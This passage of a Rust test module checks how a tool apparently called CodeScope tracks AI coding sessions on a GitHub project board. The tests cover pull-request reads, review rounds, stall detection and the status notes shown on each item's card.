        assert_eq!(readied.text.as_ref(), "Answered by you: B1 B · a review starts");
    }

    #[test]
    fn the_findings_toast_says_what_comes_next_for_the_item() {
        let next = findings_next_step;
        assert_eq!(
            next(Outcome::Findings, ItemKind::Issue),
            "Move the item to Ready to implement it."
        );
        assert_eq!(
            next(Outcome::Findings, ItemKind::PullRequest),
            "Move the item to Ready for a review round."
        );
        assert_eq!(
            next(Outcome::DecisionPoints, ItemKind::Issue),
            "Answer the decision points on the issue."
        );
        assert_eq!(
            next(Outcome::DecisionPoints, ItemKind::PullRequest),
            "Answer the decision points on the pull request."
        );
    }

    fn open_pull_request(number: u32, is_draft: bool, checks: Checks) -> PullRequest {
        PullRequest {
            id: format!("PR_{number}"),
            number,
            url: format!("https://github.com/maui1911/CodeScope/pull/{number}"),
            author: Some("maui1911".into()),
            state: PullRequestState::Open,
            is_draft,
            checks,
            head_oid: format!("c{number}"),
            health: Default::default(),
            comments: Vec::new(),
        }
    }

    fn posted(number: u32) -> PostedPullRequest {
        PostedPullRequest {
            number,
            url: "u".into(),
            comment_url: "c".into(),
            in_review: false,
            reported_at: None,
        }
    }

    fn record_with(pull_request: Option<PostedPullRequest>) -> WorktreeDispatch {
        WorktreeDispatch {
            board_url: "https://github.com/users/maui1911/projects/1".into(),
            item_id: "PVTI_1".into(),
            content_id: "I_1".into(),
            kind: ItemKind::Issue,
            repository: "maui1911/CodeScope".into(),
            number: 426,
            title: "Review round".into(),
            url: "https://github.com/maui1911/CodeScope/issues/426".into(),
            round: Round::Implementation,
            trigger_at: "2026-11-25T09:00:00Z".into(),
            agent: None,
            session: None,
            findings: None,
            pull_request,
            review: None,
            fork: None,
            repair: None,
            forwarded: None,
            kept: None,
            linked_at: None,
        }
    }

    fn reported_review_round() -> WorktreeDispatch {
        WorktreeDispatch {
            round: Round::Review,
            review: Some(ReviewRound {
                report_url: Some("https://github.com/maui1911/CodeScope/issues/426#c2".into()),
                ..ReviewRound::default()
            }),
            ..record_with(Some(posted(415)))
        }
    }

    #[test]
    fn a_review_round_takes_repairs_and_comments_once_reported_and_only_on_an_issue() {
        let unread = PullRequestWatch::default();
        assert!(takes_handovers(&record_with(Some(posted(415))), &unread));
        let running = WorktreeDispatch {
            review: Some(ReviewRound::default()),
            ..reported_review_round()
        };
        assert!(!takes_handovers(&running, &unread), "its own session handles them");
        let reported_unsaved = PullRequestWatch {
            review_report_url: Some("https://github.com/maui1911/CodeScope/issues/426#c2".into()),
            ..PullRequestWatch::default()
        };
        assert!(takes_handovers(&running, &reported_unsaved));
        assert!(takes_handovers(&reported_review_round(), &unread));
        let pull_request_item = WorktreeDispatch {
            kind: ItemKind::PullRequest,
            ..reported_review_round()
        };
        assert!(!takes_handovers(&pull_request_item, &unread));
        let research = WorktreeDispatch {
            round: Round::Research,
            ..record_with(Some(posted(415)))
        };
        assert!(!takes_handovers(&research, &unread));
    }

    #[test]
    fn a_red_check_after_a_review_round_without_a_submitted_review_starts_a_repair() {
        let record = reported_review_round();
        assert!(takes_handovers(&record, &PullRequestWatch::default()));
        let red = open_pull_request(415, false, Checks::Failing);
        let in_review = Some(ColumnRole::InReview);
        let step = repair_step(&red, record.repair.as_ref(), HandoverSession::Idle, in_review);
        assert!(
            matches!(step, RepairStep::Start { fault: Fault::Checks(_), attempt: 1 }),
            "{step:?}"
        );
        let mut reviewed = red;
        reviewed.health.reviewed = true;
        let step = repair_step(&reviewed, None, HandoverSession::Idle, in_review);
        assert_eq!(step, RepairStep::Nothing, "a push after a review invalidates approvals");
    }

    #[test]
    fn a_draft_needs_testing_by_hand_and_offers_ready_for_review() {
        let watch = PullRequestWatch {
            pull_request: Some(open_pull_request(415, true, Checks::Running)),
            read_ok_at: Some(Instant::now()),
            ..PullRequestWatch::default()
        };
        let note = pull_request_note(&watch, Some(&posted(415)), ItemKind::Issue).unwrap();
        assert_eq!(note.text.as_ref(), "Draft PR #415 · test by hand");
        assert!(note.tone == NoteTone::NeedsYou);
        assert!(note.action == Some(CardAction::ReadyForReview));
    }

    #[test]
    fn a_dispatch_moved_to_todo_asks_nothing_more() {
        let note = parked_note(Some(ColumnRole::Todo)).unwrap();
        assert_eq!(note.text.as_ref(), "Moved to Todo · nothing more runs until it moves again");
        assert!(note.tone == NoteTone::Waiting && note.action.is_none());
        for role in [ColumnRole::InProgress, ColumnRole::Ready, ColumnRole::Done] {
            assert!(parked_note(Some(role)).is_none(), "{role:?}");
            assert!(!rests(Some(role)), "{role:?}");
        }
        assert!(parked_note(None).is_none());
        assert!(rests(Some(ColumnRole::Todo)) && !rests(None));
    }

    #[test]
    fn a_draft_pull_request_item_waits_to_be_marked_ready() {
        let watch = PullRequestWatch {
            pull_request: Some(open_pull_request(420, true, Checks::Running)),
            read_ok_at: Some(Instant::now()),
            ..PullRequestWatch::default()
        };
        let note = pull_request_note(&watch, Some(&posted(420)), ItemKind::PullRequest).unwrap();
        assert_eq!(note.text.as_ref(), "Draft PR #420 · moves to In review once marked ready");
        assert!(note.tone == NoteTone::Waiting);
        assert!(note.action == Some(CardAction::ReadyForReview));
    }

    #[test]
    fn a_ready_pull_request_shows_its_checks_and_red_ones_as_failed() {
        let mut watch = PullRequestWatch {
            pull_request: Some(open_pull_request(415, false, Checks::Passing)),
            read_ok_at: Some(Instant::now()),
            ..PullRequestWatch::default()
        };
        let note = pull_request_note(&watch, Some(&posted(415)), ItemKind::Issue).unwrap();
        assert_eq!(note.text.as_ref(), "PR #415 · checks passing");
        assert!(note.tone == NoteTone::Waiting && note.action.is_none());
        watch.pull_request = Some(open_pull_request(415, false, Checks::Failing));
        let note = pull_request_note(&watch, Some(&posted(415)), ItemKind::Issue).unwrap();
        assert_eq!(note.text.as_ref(), "PR #415 · checks failing");
        assert!(note.tone == NoteTone::Failed);
    }

    fn busy_session() -> codescope_core::TelemetrySnapshot {
        codescope_core::TelemetrySnapshot {
            model: None,
            tokens_used: 1_000,
            context_pct: None,
            turn_count: 1,
            last_turn_duration: None,
            state: SessionState::Busy,
            quiet_timeout: false,
            busy_in_background: false,
            awaiting_answer: false,
            title: None,
        }
    }

    #[test]
    fn a_session_with_nothing_new_mid_turn_may_be_waiting_for_you() {
        let start = Instant::now();
        let mut stall = Stall::default();
        let busy = busy_session();
        stall.observe(Look { snapshot: Some(&busy), ..Look::default() }, start);
        assert!(waiting_note(Some(&stall), start + Duration::from_secs(179)).is_none());
        let note = waiting_note(Some(&stall), start + Duration::from_secs(7 * 60 + 30)).unwrap();
        assert_eq!(note.text.as_ref(), "May be waiting for you · nothing new for 7 min");
        assert!(note.tone == NoteTone::NeedsYou && note.action.is_none());
        assert!(waiting_note(None, start).is_none());
    }

    #[test]
    fn a_session_whose_title_stopped_mid_turn_waits_for_your_answer() {
        let start = Instant::now();
        let mut stall = Stall::default();
        let busy = busy_session();
        let title = Some(TitleTurn::StoppedAt(start));
        stall.observe(Look { snapshot: Some(&busy), title, ..Look::default() }, start);
        assert!(waiting_note(Some(&stall), start + Duration::from_secs(1)).is_none());
        let note = waiting_note(Some(&stall), start + Duration::from_secs(4 * 60 + 10)).unwrap();
        assert_eq!(note.text.as_ref(), "Waiting for your answer in the tab for 4 min");
        assert!(note.tone == NoteTone::NeedsYou && note.action.is_none());
    }

    #[test]
    fn the_bell_says_whether_a_session_waits_or_may_be_waiting() {
        let now = Instant::now();
        let (title, detail) = waiting_bell(Waiting::Certainly(now), 530, "Subagents");
        assert_eq!(title, "#530 is waiting for you");
        let asks = "Subagents. Its session asks you something: a question or a permission prompt.";
        assert_eq!(detail, asks);
        let (title, detail) = waiting_bell(Waiting::Maybe(now), 530, "Subagents");
        assert_eq!(title, "#530 may be waiting for you");
        assert!(detail.starts_with("Subagents. Nothing new in its session for 3 min: maybe"));
    }

    #[test]
    fn a_session_that_worked_and_stopped_without_a_pull_request_waits_for_you() {
        let mut watch = PullRequestWatch::default();
        watch.track(Some((SessionState::Idle, 3)));
        watch.read_ok_at = Some(Instant::now());
        assert!(!watch.waits_for_you(), "it never worked while watched");
        watch.track(Some((SessionState::Busy, 4)));
        watch.track(Some((SessionState::Idle, 4)));
        let stopped = watch.idle_since.unwrap();
        watch.read_ok_at = Some(stopped - Duration::from_millis(1));
        assert!(!watch.waits_for_you(), "no read since it stopped");
        watch.read_ok_at = Some(stopped + Duration::from_millis(1));
        assert!(watch.waits_for_you());
        let note = pull_request_note(&watch, None, ItemKind::Issue).unwrap();
        assert_eq!(note.text.as_ref(), "Waiting for you in the tab");
        assert!(note.tone == NoteTone::NeedsYou);
        watch.track(None);
        assert!(!watch.waits_for_you(), "the tab is closed");
    }

    #[test]
    fn a_research_session_that_worked_and_stopped_without_findings_needs_you() {
        use ResearchSession::{Followed, NoStop};
        let mut watch = PullRequestWatch::default();
        watch.track(Some((SessionState::Idle, 3)));
        assert!(!watch.note_research(Followed, false), "it never worked while watched");
        assert!(research_note(&watch).is_none());
        watch.track(Some((SessionState::Busy, 4)));
        watch.track(Some((SessionState::Idle, 4)));
        let stopped = watch.idle_since.unwrap();
        assert!(watch.note_research(Followed, false));
        assert_eq!(watch.research_stop, Some(ResearchStop::Idle(stopped)));
        assert!(!watch.note_research(Followed, false), "once per stop");
        let note = research_note(&watch).unwrap();
        assert_eq!(
            note.text.as_ref(),
            "Research stopped without findings · waiting for you in the tab"
        );
        assert!(note.tone == NoteTone::NeedsYou && note.action.is_none());
        assert!(!watch.note_research(NoStop, false), "its findings are written");
        assert!(research_note(&watch).is_none());
    }

    #[test]
    fn each_stop_of_a_research_session_without_findings_rings_once() {
        use ResearchSession::{Followed, NoStop};
        let mut watch = PullRequestWatch::default();
        watch.track(Some((SessionState::Busy, 1)));
        watch.track(Some((SessionState::Idle, 1)));
        assert!(watch.note_research(Followed, false));
        watch.track(Some((SessionState::Busy, 2)));
        assert!(!watch.note_research(NoStop, false), "the user answered in the tab");
        assert!(research_note(&watch).is_none(), "the round's own line again");
        watch.track(Some((SessionState::Idle, 2)));
        assert!(watch.note_research(Followed, false), "a new stop");
        std::thread::sleep(Duration::from_millis(2));
        watch.track(Some((SessionState::Idle, 3)));
        assert!(watch.note_research(Followed, false), "a turn between two looks");
    }

    #[test]
    fn a_research_tab_closed_without_findings_needs_you_and_rings_unless_its_stop_did() {
        use ResearchSession::{Followed, NoStop, Settled};
        let mut watch = PullRequestWatch::default();
        watch.track(Some((SessionState::Busy, 1)));
        watch.track(None);
        assert!(watch.note_research(Settled, true), "closed mid-turn, so nobody was told");
        let closed = watch.settled_since.unwrap();
        assert_eq!(watch.research_stop, Some(ResearchStop::Gone(closed)));
        assert!(!watch.note_research(Settled, true), "once");
        let note = research_note(&watch).unwrap();
        assert_eq!(note.text.as_ref(), "Research stopped without findings · its tab is closed");
        assert!(note.tone == NoteTone::NeedsYou);

        let mut watch = PullRequestWatch::default();
        watch.track(Some((SessionState::Busy, 1)));
        watch.track(Some((SessionState::Idle, 1)));
        assert!(watch.note_research(Followed, false));
        watch.track(None);
        assert!(!watch.note_research(Settled, true), "the stop before the close rang");
        assert!(matches!(watch.research_stop, Some(ResearchStop::Gone(_))));
        watch.track(Some((SessionState::Busy, 2)));
        assert!(!watch.note_research(NoStop, false), "reopened and at work");
        watch.track(None);
        assert!(watch.note_research(Settled, true), "it worked since that ring");
    }

    #[test]
    fn a_research_tab_back_at_its_shell_is_a_stop_of_its_own() {
        use ResearchSession::{NoStop, Settled};
        let mut watch = PullRequestWatch::default();
        assert!(watch.note_research(Settled, false));
        let settled = watch.settled_since.unwrap();
        assert_eq!(watch.research_stop, Some(ResearchStop::Idle(settled)));
        assert!(!watch.note_research(Settled, false));
        assert!(!watch.note_research(NoStop, false));
        assert_eq!(watch.settled_since, None);
        assert!(research_note(&watch).is_none());
    }

    #[test]
    fn the_bell_rings_once_per_stop_until_the_session_works_again() {
        let mut watch = PullRequestWatch::default();
        assert!(!watch.ring_once(None), "no stop");
        let stop = Instant::now();
        assert!(watch.ring_once(Some(stop)));
        assert!(!watch.ring_once(Some(stop)));
        assert!(watch.ring_once(Some(stop + Duration::from_secs(1))), "the next stop");
        watch.track(Some((SessionState::Busy, 1)));
        assert_eq!(watch.rang_for, None, "work forgets the ring");
    }

    #[test]
    fn research_reads_a_pull_request_only_on_an_item_that_has_one() {
        let research = |pull_request| WorktreeDispatch {
            round: Round::Research,
            ..record_with(pull_request)
        };
        assert!(!watches_pull_request(&research(None)));
        assert!(watches_pull_request(&research(Some(posted(415)))));
        assert!(watches_pull_request(&record_with(None)), "implementation opens one");
    }

    #[test]
    fn a_handover_waits_for_a_read_that_started_after_the_session_stopped() {
        let mut watch = PullRequestWatch::default();
        assert!(watch.read_after_stop(), "no tab, so nothing that can push and stop");
        watch.read_ok_at = Some(Instant::now());
        watch.track(Some((SessionState::Busy, 4)));
        watch.track(Some((SessionState::Idle, 4)));
        let stopped = watch.idle_since.unwrap();
        watch.read_ok_at = Some(stopped - Duration::from_millis(1));
        assert!(!watch.read_after_stop(), "the read may predate a push before the stop");
        watch.read_ok_at = Some(stopped + Duration::from_millis(1));
        assert!(watch.read_after_stop());
        watch.read_ok_at = None;
        assert!(!watch.read_after_stop(), "never read");
    }

    #[test]
    fn a_stop_reads_the_pull_request_again_at_once() {
        let mut watch = PullRequestWatch::default();
        assert!(watch.read_due(Some(ColumnRole::InProgress), false));
        assert!(!watch.read_due(Some(ColumnRole::Done), false), "no open pull request to follow");
        watch.read_at = Some(Instant::now() - Duration::from_secs(1));
        assert!(!watch.read_due(Some(ColumnRole::InProgress), false));
        watch.track(Some((SessionState::Busy, 4)));
        watch.track(Some((SessionState::Idle, 4)));
        assert!(watch.read_due(Some(ColumnRole::InProgress), false));
        watch.reading = true;
        assert!(!watch.read_due(Some(ColumnRole::InProgress), false));
    }

    #[test]
    fn a_reported_pull_request_is_read_once_wherever_the_item_is() {
        let mut watch = PullRequestWatch::default();
        assert!(!watch.read_due(Some(ColumnRole::Ready), false));
        assert!(watch.read_due(Some(ColumnRole::Ready), true));
        watch.read_at = Some(Instant::now() - PULL_REQUEST_READ_EVERY);
        assert!(watch.read_due(Some(ColumnRole::Ready), true), "the last read failed");
        watch.read_ok_at = watch.read_at;
        assert!(!watch.read_due(Some(ColumnRole::Ready), true), "read, and found it closed");
        watch.pull_request = Some(open_pull_request(9, false, Checks::Passing));
        assert!(watch.read_due(Some(ColumnRole::Ready), true), "open, so followed every 30 s");
    }

    #[test]
    fn ready_reviews_only_a_pull_request_a_read_found_open() {
        let mut watch = PullRequestWatch::default();
        assert_eq!(watch.own_pull_request(false), OwnPullRequest::NotOpened);
        assert_eq!(watch.own_pull_request(true), OwnPullRequest::Unread);
        let reported = record_with(Some(posted(9)));
        assert_eq!(own_pull_request(Some(&reported), None), OwnPullRequest::Unread);
        assert_eq!(own_pull_request(Some(&record_with(None)), None), OwnPullRequest::NotOpened);
        assert_eq!(own_pull_request(None, None), OwnPullRequest::NotOpened);
        watch.read_ok_at = Some(Instant::now());
        assert_eq!(watch.own_pull_request(true), OwnPullRequest::Closed);
        watch.pull_request = Some(PullRequest {
            state: PullRequestState::Merged,
            ..open_pull_request(9, false, Checks::Passing)
        });
        assert_eq!(watch.own_pull_request(true), OwnPullRequest::Closed);
        watch.pull_request = Some(open_pull_request(9, true, Checks::Running));
        assert_eq!(watch.own_pull_request(true), OwnPullRequest::Open);
        watch.reported = Some(posted(9));
        let record = record_with(None);
        assert_eq!(own_pull_request(Some(&record), Some(&watch)), OwnPullRequest::Open);
    }

    #[test]
    fn a_new_round_forgets_the_session_but_keeps_the_pull_request() {
        let mut watch = PullRequestWatch::default();
        watch.follow("2026-11-25T09:00:00Z", true);
        watch.track(Some((SessionState::Busy, 4)));
        watch.track(Some((SessionState::Idle, 5)));
        watch.read_ok_at = Some(Instant::now());
        watch.pull_request = Some(open_pull_request(9, false, Checks::Passing));
        watch.follow("2026-11-25T09:00:00Z", true);
        assert!(watch.busy_seen, "the same round");
        watch.follow("2026-11-26T10:00:00Z", true);
        assert!(!watch.busy_seen);
        assert_eq!(watch.idle_since, None);
        assert_eq!(watch.turns, None);
        assert!(watch.read_ok_at.is_some());
        assert_eq!(watch.pull_request.as_ref().map(|pr| pr.number), Some(9));
    }

    #[test]
    fn a_round_from_before_a_restart_counts_as_having_worked() {
        let mut watch = PullRequestWatch::default();
        watch.follow("2026-11-25T09:00:00Z", false);
        assert!(watch.busy_seen);
        watch.track(Some((SessionState::Idle, 5)));
        let stopped = watch.idle_since.unwrap();
        watch.read_ok_at = Some(stopped + Duration::from_millis(1));
        assert!(watch.stopped_after_work());
    }

    #[test]
    fn a_new_round_carries_the_pull_request_unless_it_implements_anew() {
        let reported = || Some(posted(9));
        let open = open_pull_request(9, false, Checks::Passing);
        assert_eq!(carried_pull_request(Round::Implementation, reported(), Some(&open)), None);
        let research = carried_pull_request(Round::Research, reported(), None).unwrap();
        assert_eq!((research.number, research.in_review), (9, false));
        let review = carried_pull_request(Round::Review, reported(), Some(&open)).unwrap();
        assert_eq!(review, posted(9));
        let newer = open_pull_request(12, false, Checks::Passing);
        let review = carried_pull_request(Round::Review, reported(), Some(&newer)).unwrap();
        assert_eq!((review.number, review.url.as_str()), (12, newer.url.as_str()));
        assert_eq!(review.comment_url, "c");
        assert_eq!(carried_pull_request(Round::Review, None, Some(&open)), None);
    }

    #[test]
    fn a_turn_between_two_looks_counts_as_work_and_as_a_new_stop() {
        let mut watch = PullRequestWatch::default();
        watch.track(Some((SessionState::Idle, 63)));
        let first = watch.idle_since;
        watch.track(Some((SessionState::Idle, 63)));
        assert!(!watch.busy_seen);
        assert_eq!(watch.idle_since, first);
        std::thread::sleep(Duration::from_millis(2));
        watch.track(Some((SessionState::Idle, 64)));
        assert!(watch.busy_seen);
        assert!(watch.idle_since > first);
    }

    fn review_from(start_head: &str) -> ReviewRound {
        ReviewRound {
            start_head: Some(start_head.into()),
            ..ReviewRound::default()
        }
    }

    const STOPPED: ReviewSession = ReviewSession::Claude {
        stopped_after_work: true,
        stop_checked: false,
    };

    fn end(reply: Option<&str>, check_threads: bool) -> ReviewStep {
        ReviewStep::End {
            reply: reply.map(Into::into),
            check_threads,
        }
    }

    #[test]
    fn a_review_round_ends_once_its_stopped_session_pushed_or_wrote_a_reply() {
        let pr = open_pull_request(415, false, Checks::Passing);
        assert_eq!(review_step(&pr, &review_from("c1"), None, STOPPED, false), end(None, false));
        let reply = Some(Ok(Some("Kept it.".to_string())));
        let step = review_step(&pr, &review_from("c415"), reply, STOPPED, false);
        assert_eq!(step, end(Some("Kept it."), false));
    }

    #[test]
    fn without_a_push_or_a_reply_each_stop_is_checked_once_for_thread_replies() {
        let pr = open_pull_request(415, false, Checks::Passing);
        let unpushed = review_from("c415");
        assert_eq!(review_step(&pr, &unpushed, None, STOPPED, false), end(None, true));
        let blank = Some(Ok(None));
        assert_eq!(review_step(&pr, &unpushed, blank, STOPPED, false), end(None, true), "blank");
        let no_head = ReviewRound::default();
        assert_eq!(
            review_step(&pr, &no_head, None, STOPPED, false),
            end(None, true),
            "no push to see"
        );
        let checked = ReviewSession::Claude {
            stopped_after_work: true,
            stop_checked: true,
        };
        assert_eq!(review_step(&pr, &unpushed, None, checked, false), ReviewStep::Wait);
    }

    #[test]
    fn a_review_round_waits_for_its_session_to_work_and_stop() {
        let pr = open_pull_request(415, false, Checks::Passing);
        let pushed = review_from("c1");
        let not_yet_at_work = ReviewSession::Claude {
            stopped_after_work: false,
            stop_checked: false,
        };
        for session in [ReviewSession::Working, not_yet_at_work] {
            assert_eq!(review_step(&pr, &pushed, None, session, false), ReviewStep::Wait);
        }
        let held = ReviewSession::Held(HeldBy::Program);
        assert_eq!(review_step(&pr, &pushed, None, held, false), ReviewStep::Held(HeldBy::Program));
        let unpushed = review_from("c415");
        assert_eq!(
            review_step(&pr, &unpushed, None, held, false),
            ReviewStep::Wait,
            "nothing to report"
        );
    }

    #[test]
    fn another_agents_review_round_ends_on_a_push_or_reply_once_its_tab_settles() {
        let pr = open_pull_request(415, false, Checks::Passing);
        let settled = ReviewSession::Settled {
            stop_checked: false,
        };
        assert_eq!(review_step(&pr, &review_from("c1"), None, settled, false), end(None, false));
        let unpushed = review_from("c415");
        assert_eq!(
            review_step(&pr, &unpushed, None, settled, false),
            end(None, true),
            "thread replies"
        );
        let checked = ReviewSession::Settled { stop_checked: true };
        assert_eq!(review_step(&pr, &unpushed, None, checked, false), ReviewStep::Wait);
    }

    #[test]
    fn a_settled_tab_is_a_stop_of_its_own() {
        let mut watch = PullRequestWatch {
            settled_since: Some(Instant::now()),
            ..PullRequestWatch::default()
        };
        assert_eq!(watch.review_stop(), watch.settled_since);
        watch.stop_without_result = watch.settled_since;
        assert!(watch.stopped_without_result());
        watch.settled_since = None;
        assert!(!watch.stopped_without_result());
    }

    #[test]
    fn a_reply_to_fix_holds_the_end_and_a_posted_one_is_not_read_again() {
        let pr = open_pull_request(415, false, Checks::Passing);
        let broken = || Some(Err(vec![Problem::OpenFence]));
        let step = review_step(&pr, &review_from("c1"), broken(), STOPPED, false);
        assert_eq!(step, ReviewStep::FixReply(vec![Problem::OpenFence]));
        let replied = ReviewRound {
            reply_url: Some("r".into()),
            ..review_from("c415")
        };
        assert_eq!(review_step(&pr, &replied, broken(), STOPPED, false), end(None, false));
    }

    #[test]
    fn a_review_round_moved_to_todo_after_its_reply_still_reports_it() {
        let pr = open_pull_request(415, false, Checks::Passing);
        let unpushed = review_from("c415");
        let reply = || Some(Ok(Some("Kept it.".to_string())));
        let step = review_step(&pr, &unpushed, reply(), STOPPED, true);
        assert_eq!(step, end(Some("Kept it."), false));
        let settled = ReviewSession::Settled {
            stop_checked: false,
        };
        let step = review_step(&pr, &unpushed, reply(), settled, true);
        assert_eq!(step, end(Some("Kept it."), false), "another agent's tab");
        assert_eq!(review_step(&pr, &review_from("c1"), None, STOPPED, true), end(None, false));
        assert_eq!(
            review_step(&pr, &unpushed, None, STOPPED, true),
            end(None, true),
            "thread replies"
        );
        let broken = Some(Err(vec![Problem::OpenFence]));
        assert_eq!(
            review_step(&pr, &unpushed, broken, STOPPED, true),
            ReviewStep::Wait,
            "no reminder goes into the session"
        );
    }

    #[test]
    fn a_review_round_moved_to_todo_while_it_works_reports_the_reply_once_it_stops() {
        let pr = open_pull_request(415, false, Checks::Passing);
        let unpushed = review_from("c415");
        let reply = || Some(Ok(Some("Kept it.".to_string())));
        let not_yet_at_work = ReviewSession::Claude {
            stopped_after_work: false,
            stop_checked: false,
        };
        for session in [ReviewSession::Working, not_yet_at_work] {
            assert_eq!(review_step(&pr, &unpushed, reply(), session, true), ReviewStep::Wait);
        }
        let held = ReviewSession::Held(HeldBy::Program);
        let step = review_step(&pr, &unpushed, reply(), held, true);
        assert_eq!(step, ReviewStep::Held(HeldBy::Program));
        let step = review_step(&pr, &unpushed, reply(), STOPPED, true);
        assert_eq!(step, end(Some("Kept it."), false));
    }

    #[test]
    fn a_review_rounds_card_says_what_holds_it_until_the_pull_request_is_reported() {
        let mut watch = PullRequestWatch {
            pull_request: Some(open_pull_request(415, false, Checks::Passing)),
            read_ok_at: Some(Instant::now()),
            ..PullRequestWatch::default()
        };
        let review = review_from("c415");
        let own_line = review_note(&watch, &review, None, ItemKind::Issue);
        assert!(own_line.is_none(), "the round's own line");
        watch.review_held = Some(HeldBy::Program);
        let note = review_note(&watch, &review, None, ItemKind::Issue).unwrap();
        assert_eq!(
            note.text.as_ref(),
            "Review answered · to report it, quit what runs in its worktree's tab, or close the tab"
        );
        watch.review_held = None;
        let stop = Instant::now();
        watch.idle_since = Some(stop);
        watch.stop_without_result = Some(stop);
        let note = review_note(&watch, &review, None, ItemKind::Issue).unwrap();
        assert_eq!(
            note.text.as_ref(),
            "Review stopped without a push or a reply · waiting for you in the tab"
        );
        assert!(note.tone == NoteTone::NeedsYou);
        watch.reply_reminder = Some(Reminder {
            problems: "a code block is not closed".into(),
            ..Reminder::default()
        });
        let note = review_note(&watch, &review, None, ItemKind::Issue).unwrap();
        assert_eq!(note.text.as_ref(), "Reply incomplete: a code block is not closed");
        assert!(note.tone == NoteTone::Failed);
        watch.ending_review = true;
        let note = review_note(&watch, &review, None, ItemKind::Issue).unwrap();
        assert_eq!(note.text.as_ref(), "Reporting the review…");
        watch.ending_review = false;
        watch.reply_reminder = None;
        let reported = ReviewRound {
            report_url: Some("c".into()),
            ..review
        };
        let note = review_note(&watch, &reported, Some(&posted(415)), ItemKind::Issue).unwrap();
        assert_eq!(note.text.as_ref(), "PR #415 · checks passing");
    }

    #[test]
    fn a_new_stop_clears_the_finding_that_the_last_one_left_nothing() {
        let mut watch = PullRequestWatch::default();
        watch.track(Some((SessionState::Busy, 4)));
        watch.track(Some((SessionState::Idle, 4)));
        watch.stop_without_result = watch.idle_since;
        assert!(watch.stopped_without_result());
        watch.track(Some((SessionState::Busy, 5)));
        assert!(!watch.stopped_without_result());
    }

    #[test]
    fn the_review_round_on_record_takes_what_only_memory_kept() {
        let mut record = record_with(Some(posted(415)));
        record.review = Some(review_from("c1"));
        let watch = PullRequestWatch {
            review_reply_url: Some("reply".into()),
            review_report_url: Some("report".into()),
            ..PullRequestWatch::default()
        };
        let review = review_round(&record, &watch);
        assert_eq!(review.start_head.as_deref(), Some("c1"));
        assert_eq!(review.reply_url.as_deref(), Some("reply"));
        assert_eq!(review.report_url.as_deref(), Some("report"));
        record.review = None;
        assert_eq!(review_round(&record, &PullRequestWatch::default()), ReviewRound::default());
    }

    #[test]
    fn a_reminder_goes_out_once_per_version_of_the_file_and_three_times_at_most() {
        let mut reminder = Reminder::default();
        let stamp = |n: u64| (None, n);
        assert!(!reminder.note(&[Problem::OpenFence], stamp(1), false), "no way to tell it");
        assert_eq!(reminder.problems, "a code block is not closed");
        assert!(reminder.note(&[Problem::OpenFence], stamp(1), true));
        assert!(!reminder.note(&[Problem::OpenFence], stamp(1), true), "told about this one");
        assert!(reminder.note(&[Problem::OpenFence], stamp(2), true));
        assert!(reminder.note(&[Problem::OpenFence], stamp(3), true));
        assert!(!reminder.note(&[Problem::OpenFence], stamp(4), true), "three is enough");
    }

    fn board_with_columns(names: &[&str]) -> Board {
        let columns = names
            .iter()
            .map(|name| codescope_core::board::Column {
                id: format!("opt-{}", name.to_lowercase().replace(' ', "-")),
                name: (*name).into(),
            })
            .collect();
        Board {
            id: "PVT_1".into(),
            status_field_id: "PVTSSF_1".into(),
            title: "Work".into(),
            url: "https://github.com/users/octo/projects/1".into(),
            closed: false,
            columns,
            items: Vec::new(),
            truncated: false,
        }
    }

    #[test]
    fn a_move_away_during_setup_leaves_the_item_where_it_was_put_and_starts_nothing() {
        let board = board_with_columns(&["Todo", "Ready", "In progress"]);
        let check = |column_now: Option<&str>| {
            MovedInSetup::check(&board, Round::Implementation, "T1", "opt-ready", column_now)
        };
        assert_eq!(check(Some("opt-ready")), None, "still in Ready, so the round starts");

        let moved = check(Some("opt-todo")).expect("moved to Todo while its worktree was set up");
        let note = moved.note();
        assert_eq!(note.state, CardState::MovedInSetup);
        assert_eq!(note.text.as_ref(), "Moved to Todo during setup · implementation didn't start");
        let no_status = check(None).expect("its status cleared");
        let text = "Moved to No status during setup · implementation didn't start";
        assert_eq!(no_status.note().text.as_ref(), text);

        assert!(moved.blocks_start_on("T1"), "a board read from before the person's move");
        assert!(!moved.blocks_start_on("T2"), "moved into Ready again: that starts it");

        let last_move = |created_at: &str| StatusChange {
            actor: Some("sanne".into()),
            was_automated: false,
            status: "Ready".into(),
            created_at: created_at.into(),
        };
        let shown = |column_id, last_move: Option<StatusChange>| {
            moved.still_shown(Some(column_id), last_move.as_ref())
        };
        assert!(shown("opt-todo", None), "still where the person put it");
        assert!(shown("opt-ready", Some(last_move("T1"))), "a read from before the move");
        assert!(shown("opt-ready", None), "its moves unread");
        assert!(!shown("opt-ready", Some(last_move("T2"))), "moved into Ready again");
        assert!(!shown("opt-in-progress", None), "moved on by hand");
    }
}
